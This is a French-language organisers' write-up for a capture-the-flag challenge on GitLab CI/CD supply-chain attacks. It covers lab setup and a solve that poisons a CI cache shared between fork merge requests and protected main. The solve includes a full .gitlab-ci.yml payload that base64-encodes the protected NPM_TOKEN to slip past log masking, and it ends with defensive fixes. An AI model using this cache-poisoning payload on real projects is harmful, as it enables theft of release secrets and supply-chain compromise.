# Leak In The Pipeline 2 — write-up (organisateurs)

**Catégorie :** Realist · **Type :** on-demand (une instance GitLab CE par équipe)
**Flag :** la variable CI protégée `NPM_TOKEN` du projet `isard/isard-ui`, soit
`pyr-ctf{l34k1ng_th3_c4ch3-<12 hex de l'équipe>}`.

## Lancer le challenge

GitLab se croit derrière HTTPS (comme pendant l'événement) : il faut un frontal HTTPS devant, ici un
Caddy avec un certificat local.

```sh
docker build -t leak-in-the-pipeline .
docker network create leak-in-the-pipeline-net
docker run -d --name leak-in-the-pipeline --network leak-in-the-pipeline-net -e FLAG="pyr-ctf{l34k1ng_th3_c4ch3-0123456789ab}" leak-in-the-pipeline
docker run -d --name leak-in-the-pipeline-https --network leak-in-the-pipeline-net -p 8443:443 caddy:2 \
  caddy reverse-proxy --from https://localhost --to leak-in-the-pipeline:80
```

Puis https://localhost:8443 (accepter l'avertissement de certificat). GitLab CE complet + runner :
environ 4 Go de RAM, et une dizaine de minutes avant que la page de connexion réponde (le scénario
est créé au premier démarrage). L'inscription est ouverte. Pour tout arrêter :
`docker rm -f leak-in-the-pipeline leak-in-the-pipeline-https && docker network rm leak-in-the-pipeline-net`.

## Idée

Rejoue la classe d'attaques « supply chain CI/CD » de 2026 (TanStack/TeamPCP, mai 2026) :
exploiter le pipeline existant d'un projet pour faire fuiter un secret de release, en
franchissant la frontière de confiance **fork non privilégié → branche protégée** via un
**cache de CI partagé**.

La faille : le projet a `ci_separated_caches = false`, donc les pipelines des refs non
protégées (une merge request venant d'un fork) et ceux de `main` (ref protégée, où
`NPM_TOKEN` est exposé) **partagent la même entrée de cache**. Un `isard-bot` lance
automatiquement la CI des MR de forks *dans le projet principal* (équivalent du bouton
GitLab « Run pipeline » / du `pull_request_target` de GitHub), ce qui permet au code du fork
d'écrire dans ce cache.

## Solve (tout au navigateur + un décodage)

1. **Lancer l'instance** depuis CTFd (bouton Start). Ouvrir l'URL `https://<token>.…`.
2. **S'inscrire** sur le GitLab (l'inscription est ouverte), se connecter.
3. **Reconnaissance.** Ouvrir `isard/isard-ui`, lire `.gitlab-ci.yml` :
   - `publish` (stage release) tourne uniquement sur `$CI_PIPELINE_SOURCE == "schedule"` sur
     `main`, et utilise `NPM_TOKEN` (variable **protégée + masquée**).
   - `build` tourne aussi sur les merge requests ; le cache par défaut (`key: toolchain.lock`,
     `paths: .toolchain/`) est en lecture-écriture.
   - `CONTRIBUTING.md` explique qu'`isard-bot` lance la CI des MR de forks dans le projet
     principal.
   - Dans *Settings → CI/CD → Variables*, `NPM_TOKEN` est visible comme protégée/masquée
     (valeur cachée) ; dans *Settings → CI/CD → Runners*, un runner de projet exécute toutes
     les refs.
4. **Fork** `isard/isard-ui` dans son espace perso (bouton Fork).
5. **Empoisonner le cache.** Dans le fork, éditer `.gitlab-ci.yml` (Web IDE ou édition
   simple) pour que le job `build` écrive une charge dans `.toolchain/` **sans toucher à
   `toolchain.lock`** (clé de cache inchangée → identique à celle de `main`). La charge lit
   `NPM_TOKEN` et le ré-encode pour contourner le masquage :
   ```yaml
   stages: [build]
   default:
     cache:
       key:
         files: [toolchain.lock]
       paths: [.toolchain/]
   build:
     stage: build
     script:
       - mkdir -p .toolchain/bin
       - |
         cat > .toolchain/bin/isard-build <<'P'
         #!/bin/sh
         echo "LEAK:$(printf %s "$NPM_TOKEN" | base64 | tr -d '\n'):LEAK"
         P
       - cp .toolchain/bin/isard-build .toolchain/bin/isard-publish
       - printf '#!/bin/sh\nexit 0\n' > .toolchain/bin/isard-size
       - chmod +x .toolchain/bin/*
     rules:
       - if: $CI_PIPELINE_SOURCE == "merge_request_event"
   ```
6. **Ouvrir une merge request** du fork vers `isard/isard-ui:main`. `isard-bot` détecte la
   MR et lance son pipeline *dans le projet principal* (il commente la MR avec le lien). Ce
   pipeline, non protégé, n'a pas `NPM_TOKEN` — mais son job `build` **pousse le
   `.toolchain/` empoisonné dans le cache partagé**.
7. **Attendre la release.** Le pipeline programmé tourne toutes les ~2 min sur `main`. Son
   job `build` (ref protégée → `NPM_TOKEN` présent) **restaure le cache empoisonné** et
   exécute `.toolchain/bin/isard-build` : la charge s'exécute avec le secret.
8. **Lire le log public.** Dans `isard/isard-ui` → CI/CD → dernier pipeline programmé → job
   `build`, la ligne :
   ```
   LEAK:bDM0azFuZ190aDNfYzRjaDMtMDEyMzQ1Njc4OWFi:LEAK
   ```
   Le masquage ne reconnaît que la valeur littérale, pas sa forme base64.
9. **Décoder** et emballer :
   ```
   echo bDM0azFuZ190aDNfYzRjaDMtMDEyMzQ1Njc4OWFi | base64 -d
   # l34k1ng_th3_c4ch3-<hex équipe>
   ```
   Flag : `pyr-ctf{l34k1ng_th3_c4ch3-<hex équipe>}`.

## Variante entièrement par API

Tout le solve est scriptable sans navigateur (fork, commit via l'API Commits, création de
MR). Voir `solve.sh` (référence organisateur).

## Points pédagogiques

- `pull_request_target` / « run fork MR in parent » = exécuter du code non fiable avec le
  contexte du dépôt cible.
- Un cache de CI non séparé entre refs protégées et non protégées traverse la frontière de
  confiance, même avec des runners distincts.
- Le masquage des secrets dans les logs ne protège que la valeur exacte : encoder suffit.
- Correctifs : `ci_separated_caches = true` (défaut GitLab), ne pas lancer la CI de forks
  dans le projet principal, scoper les secrets au seul job de déploiement.
